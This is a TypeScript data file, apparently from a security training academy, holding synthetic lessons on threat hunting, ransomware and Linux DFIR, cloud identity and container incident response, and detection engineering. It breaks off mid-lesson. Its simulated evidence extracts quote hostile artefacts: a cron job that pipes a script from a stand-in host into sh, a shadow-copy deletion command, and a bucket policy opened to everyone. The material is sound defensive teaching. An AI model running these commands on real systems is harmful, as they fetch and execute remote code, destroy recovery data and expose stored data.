// Batch D depth-2 lessons — SOC-301 / CLOUD-401 / DET-401 / CTI-401.
// Original synthetic training content. DET-401 receives its first
// depth module here; the other three tracks go deeper than Batch B.
import type { TrackLesson } from '../academy-types'

export const DEPTH2_SOC301_LESSONS: TrackLesson[] = [
 {
  "id": "d301-07",
  "title": "Hunt Engineering: Hypothesis, Telemetry Gaps and Negative Results",
  "mins": 32,
  "sections": [
   {
    "h": "Hypothesis before query",
    "md": "A hunt starts as a falsifiable statement: actor behaviour, expected telemetry, and what absence would mean. 'LOLBin downloads from finance hosts in 30 days' can be proven or refuted; 'look for evil' cannot. Write the hypothesis, data sources, time window and pivot plan before touching the SIEM, so results — including negatives — are interpretable."
   },
   {
    "h": "Telemetry coverage maths",
    "md": "Coverage is per-technique, not per-tool. Map each ATT&CK technique to the log source that would record it, retention, and field completeness. A hunt over 7 days of process data cannot refute a 60-day dwell. Record blind spots explicitly; a negative result inside a blind spot is no result at all."
   },
   {
    "h": "Negative results are findings",
    "md": "'No other host ran certutil -urlcache in 30 days across 4,200 endpoints' is a scoping finding that closes questions. Report the query, window, population and exclusions so another analyst can reproduce it. Hunts that only report hits teach the team nothing about prevalence or baseline."
   },
   {
    "h": "Pivot discipline",
    "md": "Each pivot must change a decision: host to identity, identity to mailbox rules, domain to certificate history. Stop when pivots stop changing scope, containment or detection. Document dead ends briefly — they prevent the next analyst repeating them during a live incident."
   },
   {
    "h": "From hunt to detection",
    "md": "A successful hunt becomes a detection candidate only after false-positive economics: expected daily volume, tuning fields, owner and review cadence. A hunt query that fired once on real evil but would fire 400 times a day on admins is a hunt, not a rule."
   }
  ],
  "tips": [
   "Hypothesis first, query second",
   "Map coverage per technique",
   "Report negatives with population",
   "Pivot only to change decisions"
  ],
  "objectives": [
   "Write falsifiable hunt hypotheses with telemetry expectations",
   "Quantify coverage and retention blind spots",
   "Report negative results reproducibly",
   "Apply pivot discipline under time pressure",
   "Convert hunts to detections with FP economics"
  ],
  "worked": {
   "scenario": "Finance host ran certutil download; scope unknown. Synthetic training data.",
   "steps": [
    {
     "action": "Hypothesis",
     "detail": "Certutil downloads estate-wide in 30 days would show in process telemetry."
    },
    {
     "action": "Hunt",
     "detail": "Fleet query returns one host; negative across 4,200 endpoints recorded."
    },
    {
     "action": "Convert",
     "detail": "Sigma rule proposed with parent-process tuning and FP estimate."
    }
   ],
   "verdict": "Scope closed by a reproducible negative; detection shipped with tuning."
  },
  "mistakes": [
   "Hunting without a hypothesis",
   "Treating no hits as proof of safety in a blind spot",
   "Shipping hunt queries as rules without FP maths"
  ],
  "practice": {
   "guided": "Write a hypothesis and negative-result report for a LOLBin hunt.",
   "challenge": "Estimate daily FP volume and defend rule vs hunt-only. Defend the verdict with evidence."
  },
  "takeaway": "Engineered hunts produce decisions even when they find nothing — that is the senior difference.",
  "intro": "Senior hunting is engineering: hypothesis, coverage, reproducible negatives and detection conversion, not heroic querying.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Hypothesis",
    "normal": "Falsifiable, telemetry named",
    "suspicious": "Vague 'find evil'",
    "note": "Write before querying"
   },
   {
    "context": "Negative",
    "normal": "Population, window, query stated",
    "suspicious": "'Nothing found'",
    "note": "Reproducible or it did not happen"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Coverage limits stated with every conclusion."
   }
  ],
  "evidence": [
   {
    "label": "Hunt record extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "hypothesis=certutil-download fleet=4200 window=30d hits=1 host=WS-FIN-014\ncoverage=process telemetry 30d, proxy 90d, dns 14d blind_spot=dns>14d",
    "proves": "One-host scope inside stated coverage.",
    "doesNotProve": "Absence outside retention or in unlogged techniques."
   }
  ],
  "interview": [
   "What makes a hypothesis falsifiable?",
   "How do you report a negative hunt?",
   "When does a hunt become a detection?"
  ],
  "refs": [
   {
    "label": "MITRE ATT&CK",
    "note": "Technique-to-telemetry mapping"
   },
   {
    "label": "Hunt maturity models",
    "note": "Coverage and repeatability"
   }
  ],
  "summary": {
   "keyPoints": [
    "Hypothesis before query",
    "Coverage is per-technique",
    "Negatives are findings",
    "FP economics gate detections"
   ],
   "next": "Next, ransomware DFIR timeline and recovery decisions."
  }
 },
 {
  "id": "d301-08",
  "title": "Ransomware DFIR: Encryption Timeline, Shadow Copies and Recovery Decisions",
  "mins": 34,
  "sections": [
   {
    "h": "Encryption timeline",
    "md": "Reconstruct first encryption from file-modification bursts, ransom-note drops, shadow-copy deletion (vssadmin, wbadmin, bcdedit), service stops and backup tampering. The gap between initial access and encryption is dwell; the gap between encryption start and detection is response latency. Both numbers belong in the report."
   },
   {
    "h": "Shadow copies and backups",
    "md": "Attackers delete shadow copies and hunt backup infrastructure before encrypting. Check VSS deletion events, backup job failures, immutable/air-gapped copies and restore-test history. 'We have backups' is not recovery evidence — a timed, successful restore test is."
   },
   {
    "h": "Scope before restore",
    "md": "Restoring into a still-compromised identity plane re-encrypts. Eradicate persistence, reset privileged credentials, and validate backup integrity (encryption can pre-date detonation in backups) before mass restore. Sequence: contain, scope, eradicate, restore in priority order."
   },
   {
    "h": "Negotiation and payment reality",
    "md": "Payment does not guarantee decryption, data deletion, or non-re-extortion, and may breach sanctions/policy. The analyst role is evidence: exfiltration proof, data sensitivity, downtime cost — decisions belong to executives, counsel and insurers with that evidence in hand."
   },
   {
    "h": "Recovery metrics",
    "md": "Report RTO/RPO achieved vs promised, data-loss window, and which systems returned in which order. Feed every gap — untested backups, flat network, shared admin — into detection and architecture backlogs with owners."
   }
  ],
  "tips": [
   "Timeline dwell and latency",
   "Restore tests beat backup claims",
   "Eradicate before restoring",
   "Evidence for executives, not payment advice"
  ],
  "objectives": [
   "Build an encryption timeline from host artefacts",
   "Assess shadow-copy and backup tampering",
   "Sequence eradication before restore",
   "Present exfiltration/downtime evidence for decisions",
   "Report recovery metrics honestly"
  ],
  "worked": {
   "scenario": "File server encrypted 03:12; notes on 40 hosts. Synthetic training data.",
   "steps": [
    {
     "action": "Timeline",
     "detail": "VSS deletion 02:58, encryption burst 03:12, detection 03:40."
    },
    {
     "action": "Scope",
     "detail": "Identity persistence found; privileged resets before restore."
    },
    {
     "action": "Recover",
     "detail": "Immutable backup restored, RPO 6h, RTO 11h reported."
    }
   ],
   "verdict": "Recovery sequenced after eradication; metrics reported without varnish."
  },
  "mistakes": [
   "Restoring before eradicating persistence",
   "Calling backups recovery without restore tests",
   "Advising payment as an analyst"
  ],
  "practice": {
   "guided": "Build the encryption timeline from the artefact extract, writing down each pivot and the evidence that justified it.",
   "challenge": "Decide restore order and defend it. Defend the verdict with evidence."
  },
  "takeaway": "Ransomware response is timeline, eradication and proven recovery — in that order.",
  "intro": "Ransomware DFIR joins host forensics to recovery decisions executives must make under pressure.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Backups",
    "normal": "Immutable, restore-tested",
    "suspicious": "Job success emails only",
    "note": "Test restores on a cadence"
   },
   {
    "context": "Timeline",
    "normal": "Dwell and latency separated",
    "suspicious": "Only detonation time",
    "note": "Both gaps drive fixes"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Exfil claims need data evidence."
   }
  ],
  "evidence": [
   {
    "label": "Ransomware artefact extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "vssadmin delete shadows 02:58 host=FS-01\nfile_mod_burst=18240 files 03:12 ransom_note=README-RESTORE.txt\nbackup=immutable copy 21:00 restore_test=passed 2026-12-20",
    "proves": "Encryption sequence and a tested recovery point.",
    "doesNotProve": "That exfiltration did or did not happen."
   }
  ],
  "interview": [
   "What proves recovery capability?",
   "Why eradicate before restore?",
   "What evidence do executives need?"
  ],
  "refs": [
   {
    "label": "CISA ransomware guidance",
    "note": "Prevention and response"
   },
   {
    "label": "NIST SP 800-184",
    "note": "Recovery planning"
   }
  ],
  "summary": {
   "keyPoints": [
    "Dwell vs latency",
    "VSS deletion precedes encryption",
    "Eradicate, then restore",
    "RTO/RPO reported honestly"
   ],
   "next": "Next, Linux DFIR persistence and audit trails."
  }
 },
 {
  "id": "d301-09",
  "title": "Linux DFIR: Journal, Auditd, Cron and SSH Persistence",
  "mins": 32,
  "sections": [
   {
    "h": "Journal and auth trail",
    "md": "systemd-journald, /var/log/auth.log (or secure), wtmp/btmp and last/lastb reconstruct logons, sudo use and service changes. Journal persistence and forwarding decide what survives reboot and attacker cleanup; check for journal gaps and rotated/deleted logs as anti-forensics signals."
   },
   {
    "h": "Auditd and execve",
    "md": "auditd execve rules record command execution with auid — the original login identity even after sudo/su. That auid chain is how you attribute root actions to a person. Without auditd, shell history is attacker-editable and often absent; say so in the report."
   },
   {
    "h": "Persistence catalogue",
    "md": "Cron (user, /etc/cron.d, anacron), systemd services/timers, SSH authorized_keys, shell profiles, LD_PRELOAD, PAM modules and modified binaries. Enumerate all of them on every scoped host; removing one cron job while an authorized_key remains is not eradication."
   },
   {
    "h": "SSH attack surface",
    "md": "Password spraying, key theft and agent forwarding abuse leave auth.log patterns: accepted publickey from new sources, failed bursts, and sessions without corresponding jump-host records. Correlate source, key fingerprint and account across the fleet."
   },
   {
    "h": "Triage order",
    "md": "Preserve volatile state (processes, connections, logged-in users), image or snapshot, then artefacts. On cloud VMs, snapshot before termination — termination destroys the evidence and the timeline with it."
   }
  ],
  "tips": [
   "auid attributes root actions",
   "Enumerate every persistence class",
   "Snapshot before terminate",
   "History files are not evidence"
  ],
  "objectives": [
   "Reconstruct Linux logons from journal/auth records",
   "Use auditd auid for attribution",
   "Enumerate cron/systemd/SSH persistence",
   "Hunt SSH abuse patterns fleet-wide",
   "Preserve volatile and disk evidence in order"
  ],
  "worked": {
   "scenario": "Linux jump host shows new cron job. Synthetic training data.",
   "steps": [
    {
     "action": "Trail",
     "detail": "auth.log: publickey accept from new IP, sudo to root."
    },
    {
     "action": "Persistence",
     "detail": "Cron + authorized_keys + systemd timer found."
    },
    {
     "action": "Eradicate",
     "detail": "All three removed, keys rotated, fleet hunt negative."
    }
   ],
   "verdict": "Three persistence mechanisms; removing one would have failed."
  },
  "mistakes": [
   "Trusting shell history",
   "Removing one persistence mechanism",
   "Terminating cloud VMs before snapshot"
  ],
  "practice": {
   "guided": "Enumerate persistence on the artefact extract host, writing down each pivot and the evidence that justified it.",
   "challenge": "Attribute the root actions. Defend the verdict with evidence."
  },
  "takeaway": "Linux DFIR is auid attribution plus a complete persistence catalogue — partial eradication is re-compromise.",
  "intro": "Linux hosts hide persistence in plain sight: cron, timers, keys and PAM. This lesson enumerates them all.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Attribution",
    "normal": "auditd auid chain",
    "suspicious": "Shell history",
    "note": "History is editable"
   },
   {
    "context": "Persistence",
    "normal": "All classes checked",
    "suspicious": "One cron removed",
    "note": "Catalogue or fail"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Gaps stated as anti-forensics signals."
   }
  ],
  "evidence": [
   {
    "label": "Linux artefact extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "auth.log Accepted publickey for deploy from 203.0.113.55 fingerprint=SHA256:abc\ncron /etc/cron.d/updater curl https://cdn-files.example/x | sh\nauthorized_keys new key comment=backup@laptop systemd timer=update-check.timer",
    "proves": "New SSH access plus three persistence mechanisms.",
    "doesNotProve": "Which human held the key."
   }
  ],
  "interview": [
   "What does auid prove?",
   "Name five Linux persistence classes.",
   "Why snapshot before terminate?"
  ],
  "refs": [
   {
    "label": "auditd documentation",
    "note": "Execve and auid"
   },
   {
    "label": "MITRE ATT&CK Linux",
    "note": "Persistence techniques"
   }
  ],
  "summary": {
   "keyPoints": [
    "Journal/auth trail",
    "auid attribution",
    "Persistence catalogue",
    "Snapshot first"
   ],
   "next": "Next track module: hunt, ransomware and Linux depth complete."
  }
 }
]

export const DEPTH2_CLOUD401_LESSONS: TrackLesson[] = [
 {
  "id": "dcloud-07",
  "title": "Entra ID Protection: Risk, Conditional Access Evaluation and Token Replay",
  "mins": 32,
  "sections": [
   {
    "h": "Risk signals",
    "md": "Entra ID Protection scores user and sign-in risk from anonymized IP, unfamiliar features, leaked credentials, token anomalies and impossible travel. Risk is a probability input to policy, not a verdict: high risk plus successful sign-in plus sensitive app is the revoke-now combination."
   },
   {
    "h": "Conditional Access evaluation",
    "md": "CA policies evaluate assignment, conditions (device, location, client app, risk) and grant controls (MFA, compliant device, password change). Sign-in logs show which policies applied, succeeded or failed — read the evaluation, not just the result, when a bypass is suspected."
   },
   {
    "h": "Token replay and AiTM",
    "md": "Adversary-in-the-middle phishing steals session cookies, replaying them past MFA. Signals: token issuer anomaly, session from new ASN/device mid-lifetime, impossible travel without new authentication. Response is revoke sessions (refresh tokens), not just password reset."
   },
   {
    "h": "Legacy auth and app passwords",
    "md": "IMAP/POP/SMTP AUTH bypass MFA and CA richness. Block legacy authentication, inventory service accounts, and watch for app-password creation after compromise — persistence that survives password resets."
   },
   {
    "h": "Break-glass and exclusions",
    "md": "Emergency accounts excluded from CA are attack targets and audit findings. Monitor every break-glass sign-in, keep exclusions minimal, and test that exclusions cannot be quietly widened by a compromised admin."
   }
  ],
  "tips": [
   "Risk is input, not verdict",
   "Read CA evaluation, not just result",
   "Revoke sessions for token theft",
   "Legacy auth bypasses MFA"
  ],
  "objectives": [
   "Interpret Entra risk detections in context",
   "Read Conditional Access evaluation in sign-in logs",
   "Detect and respond to token replay/AiTM",
   "Close legacy-auth persistence",
   "Audit break-glass exclusions"
  ],
  "worked": {
   "scenario": "High-risk sign-in succeeds to Exchange. Synthetic training data.",
   "steps": [
    {
     "action": "Risk",
     "detail": "Anonymized IP + unfamiliar features, CA required MFA, token replay suspected."
    },
    {
     "action": "Contain",
     "detail": "Sessions revoked, password reset, inbox rules checked."
    },
    {
     "action": "Harden",
     "detail": "Legacy auth blocked, break-glass alerting verified."
    }
   ],
   "verdict": "Session revocation, not password reset alone, closed the replay."
  },
  "mistakes": [
   "Password reset without session revocation",
   "Treating risk score as verdict",
   "Ignoring CA exclusions"
  ],
  "practice": {
   "guided": "Evaluate the sign-in extract against CA policy, writing down each pivot and the evidence that justified it.",
   "challenge": "Decide revoke vs monitor. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Identity response is sessions and policy evaluation — passwords are only one factor.",
  "intro": "Entra ID Protection and Conditional Access decide who gets in; token replay decides who stays in.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Risk",
    "normal": "Probability input to policy",
    "suspicious": "Verdict",
    "note": "Combine with success + app"
   },
   {
    "context": "Sessions",
    "normal": "Revoked on token theft",
    "suspicious": "Password reset only",
    "note": "Refresh tokens persist"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "CA evaluation read per sign-in."
   }
  ],
  "evidence": [
   {
    "label": "Entra sign-in extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "user=m.petrova risk=high anonymizedIPAddress result=success app=Exchange\nCA policies applied: MFA satisfied (replayed session) device=unknown\ntokenIssuerAnomaly=medium ASN change mid-session",
    "proves": "Successful high-risk access consistent with token replay.",
    "doesNotProve": "That MFA was freshly performed by the user."
   }
  ],
  "interview": [
   "Risk vs verdict?",
   "Why revoke sessions?",
   "What does CA evaluation show?"
  ],
  "refs": [
   {
    "label": "Microsoft Entra documentation",
    "note": "ID Protection and CA"
   },
   {
    "label": "SC-200 objectives",
    "note": "Identity protection"
   }
  ],
  "summary": {
   "keyPoints": [
    "Risk signals",
    "CA evaluation",
    "Token replay response",
    "Legacy auth closure"
   ],
   "next": "Next, AWS control-plane investigation."
  }
 },
 {
  "id": "dcloud-08",
  "title": "AWS Control Plane: CloudTrail, IAM Persistence and GuardDuty Triage",
  "mins": 32,
  "sections": [
   {
    "h": "CloudTrail as ground truth",
    "md": "Management events record who called which API from where; data events (S3/Lambda) are separate and often off for cost. Trail gaps, disabled logging (StopLogging, DeleteTrail) and region-hopping are findings. Organization trails beat per-account trails attackers can silence."
   },
   {
    "h": "IAM persistence catalogue",
    "md": "New users/access keys, login profiles, policy version updates, role trust widening, federation providers and Lambda triggers. Enumerate credential creation and policy changes for every scoped principal; rotating one key while a second exists is theatre."
   },
   {
    "h": "GuardDuty triage",
    "md": "GuardDuty findings (credential exfiltration, crypto mining, Tor, unusual API) are leads with severity and evidence links. Triage by principal privilege and corroborating CloudTrail, not by finding count. Suppression rules need expiry and owner."
   },
   {
    "h": "Storage and snapshot exfiltration",
    "md": "S3 policy/ACL changes, snapshot sharing to external accounts and RDS snapshot exports move data without touching hosts. Hunt PutBucketPolicy, ModifySnapshotAttribute and sharing events after any identity compromise."
   },
   {
    "h": "Containment order",
    "md": "Disable keys, revoke sessions (aws:TokenIssueTime policies), remove persistence, then rotate. Deleting the user first destroys attribution evidence in CloudTrail queries — preserve principal IDs in the report."
   }
  ],
  "tips": [
   "Org trail beats account trail",
   "Enumerate IAM persistence fully",
   "GuardDuty is leads, not verdicts",
   "Snapshot sharing is exfiltration"
  ],
  "objectives": [
   "Read CloudTrail management vs data events",
   "Enumerate IAM persistence mechanisms",
   "Triage GuardDuty with corroboration",
   "Hunt storage/snapshot sharing",
   "Contain without destroying attribution"
  ],
  "worked": {
   "scenario": "GuardDuty flags credential exfiltration. Synthetic training data.",
   "steps": [
    {
     "action": "Trail",
     "detail": "CreateAccessKey + PutBucketPolicy from new ASN."
    },
    {
     "action": "Persistence",
     "detail": "Second key and widened role trust found."
    },
    {
     "action": "Contain",
     "detail": "Keys disabled, sessions revoked, sharing reverted."
    }
   ],
   "verdict": "Full IAM persistence catalogue removed, evidence preserved."
  },
  "mistakes": [
   "Rotating one key of two",
   "Deleting principal before recording IDs",
   "Trusting finding count over privilege"
  ],
  "practice": {
   "guided": "Sequence the CloudTrail extract, writing down each pivot and the evidence that justified it.",
   "challenge": "List persistence to remove. Defend the verdict with evidence."
  },
  "takeaway": "AWS IR is CloudTrail truth plus a complete IAM persistence sweep.",
  "intro": "AWS compromise lives in the control plane: keys, policies, sharing and trails.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Logging",
    "normal": "Organization trail, all regions",
    "suspicious": "Single account trail",
    "note": "Attackers silence local trails"
   },
   {
    "context": "Persistence",
    "normal": "Keys, policies, trust, federation",
    "suspicious": "One key rotated",
    "note": "Catalogue or fail"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "GuardDuty corroborated in CloudTrail."
   }
  ],
  "evidence": [
   {
    "label": "CloudTrail extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "CreateAccessKey user=deploy source=203.0.113.55\nPutBucketPolicy bucket=finance-exports principal=* \nModifySnapshotAttribute snapshot=snap-01 shared=external-account",
    "proves": "Credential creation plus public storage and snapshot sharing.",
    "doesNotProve": "Data actually read from the bucket."
   }
  ],
  "interview": [
   "Management vs data events?",
   "Name IAM persistence classes.",
   "GuardDuty triage order?"
  ],
  "refs": [
   {
    "label": "AWS CloudTrail documentation",
    "note": "Event types"
   },
   {
    "label": "GuardDuty documentation",
    "note": "Finding types"
   }
  ],
  "summary": {
   "keyPoints": [
    "CloudTrail truth",
    "IAM persistence catalogue",
    "GuardDuty triage",
    "Sharing = exfiltration"
   ],
   "next": "Next, Kubernetes and container IR."
  }
 },
 {
  "id": "dcloud-09",
  "title": "Kubernetes and Container IR: Audit Logs, Image Provenance and Runtime Escape",
  "mins": 32,
  "sections": [
   {
    "h": "Audit log first",
    "md": "Kubernetes audit logs record API verbs, users/service accounts, resources and source IPs. Exec into pods, secret reads, rolebinding creation and privileged pod creation are the IR-relevant verbs. Without audit logging, cluster IR is guesswork — state that gap."
   },
   {
    "h": "Image provenance",
    "md": "Running image digest vs registry digest, signature verification (cosign/SLSA), and admission policy decide whether the workload is what CI built. A mutable :latest tag proves nothing; digest pinning plus signature policy is provenance."
   },
   {
    "h": "Runtime escape signals",
    "md": "Privileged containers, hostPath mounts, hostNetwork, dangerous capabilities (SYS_ADMIN), and service-account token use from unexpected pods. Escape turns one pod into node, then cluster, then cloud metadata credentials."
   },
   {
    "h": "Cloud metadata pivot",
    "md": "Pod to node to instance metadata (IMDS) to cloud IAM is the classic escalation. Block metadata from pods, enforce IRSA/workload identity least privilege, and hunt metadata access from container network ranges."
   },
   {
    "h": "Containment without killing evidence",
    "md": "Cordon node, snapshot volumes, capture pod specs/logs, then evict. Deleting the pod first deletes logs, filesystem and the timeline. Preserve image digest and service-account identity for the report."
   }
  ],
  "tips": [
   "Audit verbs tell the story",
   "Digest + signature = provenance",
   "Privileged pod = escape path",
   "Snapshot before evict"
  ],
  "objectives": [
   "Read Kubernetes audit logs for IR verbs",
   "Verify image provenance by digest/signature",
   "Spot runtime escape configurations",
   "Trace metadata-credential pivots",
   "Contain while preserving evidence"
  ],
  "worked": {
   "scenario": "Privileged pod execs and reads secrets. Synthetic training data.",
   "steps": [
    {
     "action": "Audit",
     "detail": "exec + secret read by service account from new IP."
    },
    {
     "action": "Escape",
     "detail": "hostPath + SYS_ADMIN, metadata accessed."
    },
    {
     "action": "Contain",
     "detail": "Node cordoned, volumes snapshotted, identity revoked."
    }
   ],
   "verdict": "Cluster-to-cloud pivot contained with evidence intact."
  },
  "mistakes": [
   "Deleting pods before capturing logs",
   "Trusting :latest tags",
   "Ignoring service-account identity"
  ],
  "practice": {
   "guided": "Read the audit extract and scope the escape, writing down each pivot and the evidence that justified it.",
   "challenge": "Order containment steps. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Container IR is audit verbs, provenance and escape paths — preserve before evicting.",
  "intro": "Kubernetes compromise escalates pod to node to cloud; audit logs and provenance prove each hop.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Provenance",
    "normal": "Digest-pinned, signed images",
    "suspicious": "Mutable tags",
    "note": "Tags prove nothing"
   },
   {
    "context": "Evidence",
    "normal": "Snapshot/capture before evict",
    "suspicious": "Delete pod first",
    "note": "Logs die with pods"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Audit gaps stated plainly."
   }
  ],
  "evidence": [
   {
    "label": "Kubernetes audit extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "verb=create resource=pods/exec user=system:serviceaccount:prod:api src=203.0.113.55\nverb=get resource=secrets name=db-creds\npod spec privileged=true hostPath=/ capabilities=SYS_ADMIN",
    "proves": "Exec, secret access and an escape-ready pod spec.",
    "doesNotProve": "Which data left the cluster."
   }
  ],
  "interview": [
   "Which audit verbs matter?",
   "Digest vs tag?",
   "Escape configuration signals?"
  ],
  "refs": [
   {
    "label": "Kubernetes audit documentation",
    "note": "Audit policy"
   },
   {
    "label": "SLSA/cosign",
    "note": "Image provenance"
   }
  ],
  "summary": {
   "keyPoints": [
    "Audit first",
    "Provenance by digest",
    "Escape signals",
    "Preserve then evict"
   ],
   "next": "Cloud depth complete: identity, AWS and containers."
  }
 }
]

export const DEPTH2_DET401_LESSONS: TrackLesson[] = [
 {
  "id": "ddet-01",
  "title": "Detection-as-Code: Sigma Lifecycle, Tests and CI Gates",
  "mins": 30,
  "sections": [
   {
    "h": "Rule as code",
    "md": "Detections live in Git with review, versioning and ownership like software. Every rule carries metadata: author, date, ATT&CK mapping, data source, false-positive notes and test evidence. A rule without an owner decays silently when telemetry changes."
   },
   {
    "h": "Test fixtures",
    "md": "Positive fixtures (attack events that must fire) and negative fixtures (benign lookalikes that must not) run in CI on every change. Sigma conversion to SPL/KQL/ES|QL is tested per backend — a rule that converts but changes semantics is a failed test."
   },
   {
    "h": "CI gates",
    "md": "Lint (schema, modifiers), unit tests (fixtures), coverage checks (technique mapping), and performance checks (query cost) gate merges. Breaking telemetry changes fail the build loudly instead of blinding the SOC quietly."
   },
   {
    "h": "Rollout and rollback",
    "md": "New rules deploy in audit/monitor mode, measure volume and FP rate, then promote to alerting. Rollback is one revert. Alerting on day one without volume data is how SOCs learn to ignore a rule forever."
   },
   {
    "h": "Lifecycle review",
    "md": "Quarterly review: fired? true positives? tuning debt? telemetry still present? Rules that never fire and cannot be tested are deleted or reworked — dead rules create false coverage maps."
   }
  ],
  "tips": [
   "Owner or decay",
   "Fixtures positive and negative",
   "CI gates merges",
   "Audit mode before alerting"
  ],
  "objectives": [
   "Structure Sigma rules with lifecycle metadata",
   "Build positive/negative test fixtures",
   "Design CI gates for detection repos",
   "Roll out via audit mode with metrics",
   "Review and retire dead rules"
  ],
  "worked": {
   "scenario": "New certutil rule ready. Synthetic training data.",
   "steps": [
    {
     "action": "Fixtures",
     "detail": "Attack event fires; admin certutil -verify does not."
    },
    {
     "action": "CI",
     "detail": "Conversion to SPL/KQL tested, cost checked."
    },
    {
     "action": "Rollout",
     "detail": "Audit mode 7 days, FP rate 2%, promoted."
    }
   ],
   "verdict": "Rule promoted on evidence, rollback ready."
  },
  "mistakes": [
   "Alerting day one without volume data",
   "No negative fixtures",
   "Ownerless rules"
  ],
  "practice": {
   "guided": "Write fixtures for the certutil rule, writing down each pivot and the evidence that justified it.",
   "challenge": "Design its rollout. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Detection-as-code is software engineering applied to adversary behaviour.",
  "intro": "Sigma rules deserve Git, tests, CI and lifecycle review — not wiki pages.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Testing",
    "normal": "Positive + negative fixtures",
    "suspicious": "Only attack sample",
    "note": "Precision proven"
   },
   {
    "context": "Rollout",
    "normal": "Audit mode, measured FP",
    "suspicious": "Alert immediately",
    "note": "Volume before paging"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Conversion semantics tested."
   }
  ],
  "evidence": [
   {
    "label": "Detection repo extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "rule=certutil-download owner=det-team attck=T1105\nfixtures positive=3 negative=5 backends=spl,kql ci=pass\naudit_mode=7d volume=14/day fp=2%",
    "proves": "Tested rule with measured rollout data.",
    "doesNotProve": "Future telemetry changes."
   }
  ],
  "interview": [
   "Positive vs negative fixtures?",
   "CI gates for detections?",
   "Why audit mode first?"
  ],
  "refs": [
   {
    "label": "Sigma specification",
    "note": "Rule format"
   },
   {
    "label": "Detection-as-code practice",
    "note": "Lifecycle"
   }
  ],
  "summary": {
   "keyPoints": [
    "Rule as code",
    "Fixtures",
    "CI gates",
    "Measured rollout"
   ],
   "next": "Next, telemetry engineering and cost."
  }
 },
 {
  "id": "ddet-02",
  "title": "Telemetry Engineering: Coverage, Cost and Data Quality",
  "mins": 30,
  "sections": [
   {
    "h": "Coverage mapping",
    "md": "Map ATT&CK techniques to data sources, fields and retention. Coverage claims need the field level: process creation without command line cannot support encoded-PowerShell detection. Gaps become collection backlog items with risk ranking."
   },
   {
    "h": "Data quality",
    "md": "Parsing failures, clock skew, missing fields, duplicated events and silent source outages blind detections. Monitor ingestion volume per source with anomaly alerts — a source dropping to zero is a detection incident, not a quiet day."
   },
   {
    "h": "Cost engineering",
    "md": "SIEM cost follows ingestion and retention. Tier data: hot for detection, warm/cold for hunt, summary indexes for baselines. Filter noise at source (health checks, verbose debug) with documented exclusions attackers cannot hide inside."
   },
   {
    "h": "Schema normalisation",
    "md": "CIM/OCSF-style normalisation lets one detection run across vendors. Field mapping errors are detection bugs: test normalised fields in CI when parsers change, and version schemas like APIs."
   },
   {
    "h": "Retention vs investigation",
    "md": "Retention must cover dwell plus investigation time. 30-day hot retention against 60-day dwell means scoping fails. Set retention from threat model and legal duties, then engineer cost to fit — not the reverse."
   }
  ],
  "tips": [
   "Field-level coverage",
   "Zero ingestion is an incident",
   "Tier by use, filter noise",
   "Retention from dwell maths"
  ],
  "objectives": [
   "Map technique coverage to fields/retention",
   "Monitor data quality and source outages",
   "Engineer ingestion cost by tiering/filtering",
   "Normalise schemas safely",
   "Set retention from dwell requirements"
  ],
  "worked": {
   "scenario": "Process logs arrive without command lines. Synthetic training data.",
   "steps": [
    {
     "action": "Gap",
     "detail": "Encoded-PowerShell detection blind; field mapping fixed."
    },
    {
     "action": "Quality",
     "detail": "Ingestion anomaly alert added per source."
    },
    {
     "action": "Cost",
     "detail": "Debug noise filtered, summary index for baselines."
    }
   ],
   "verdict": "Coverage restored and cost controlled with evidence."
  },
  "mistakes": [
   "Coverage claims without fields",
   "Silent source outages",
   "Retention shorter than dwell"
  ],
  "practice": {
   "guided": "Map coverage for three techniques, writing down each pivot and the evidence that justified it.",
   "challenge": "Propose cost tiers. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Telemetry is the detection product — rules are only its interface.",
  "intro": "Coverage, quality, cost and retention decide whether detections can work at all.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Coverage",
    "normal": "Technique + field + retention",
    "suspicious": "Tool installed",
    "note": "Fields decide"
   },
   {
    "context": "Quality",
    "normal": "Ingestion monitored",
    "suspicious": "Quiet = safe",
    "note": "Zero is an incident"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Parser changes tested."
   }
  ],
  "evidence": [
   {
    "label": "Telemetry extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
